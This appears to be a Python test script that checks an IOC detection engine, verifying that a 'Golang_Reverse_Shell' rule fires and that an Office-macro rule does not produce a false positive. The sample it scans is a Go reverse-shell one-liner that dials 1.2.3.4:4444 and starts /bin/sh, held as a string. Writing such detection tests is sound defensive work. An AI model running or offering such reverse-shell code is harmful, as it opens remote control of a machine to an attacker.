import sys
import os
import logging

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger("IOCVerifier")

# Add rules/IOC directory to path
sys.path.append(os.path.join(os.getcwd(), 'rules', 'IOC'))
try:
    from ioc_manager import IOCManager
except ImportError:
    sys.path.append(os.path.join(os.getcwd()))
    try:
        from rules.IOC.ioc_manager import IOCManager
    except ImportError:
        logger.error("Failed to import IOCManager")
        sys.exit(1)

def verify_golang():
    logger.info("Initializing IOC Manager...")
    try:
        rules_dir = os.path.join(os.getcwd(), 'rules', 'IOC')
        manager = IOCManager(rules_dir)
    except Exception as e:
        logger.error(f"Failed to initialize Manager: {e}")
        return

    # Payload from the report
    payload = 'package main;import("net";"os/exec");func main(){c,_:=net.Dial("tcp","1.2.3.4:4444");cmd:=exec.Command("/bin/sh");cmd.Run()}'
    
    logger.info(f"Scanning payload: {payload[:50]}...")
    detections = manager.scan_content(payload, "golang_test")
    
    found_golang = False
    found_macro = False
    
    for d in detections:
        logger.info(f"Detection: {d['rule_name']}")
        if d['rule_name'] == 'Golang_Reverse_Shell':
            found_golang = True
        if d['rule_name'] == 'Office_Macro_Indicators':
            found_macro = True
            
    if found_golang:
        logger.info("SUCCESS: Golang rule triggered.")
    else:
        logger.error("FAILURE: Golang rule did NOT trigger.")

    if found_macro:
        logger.error("FAILURE: Office Macro rule triggered (False Positive).")
    else:
        logger.info("SUCCESS: Office Macro rule did NOT trigger.")

if __name__ == "__main__":
    verify_golang()
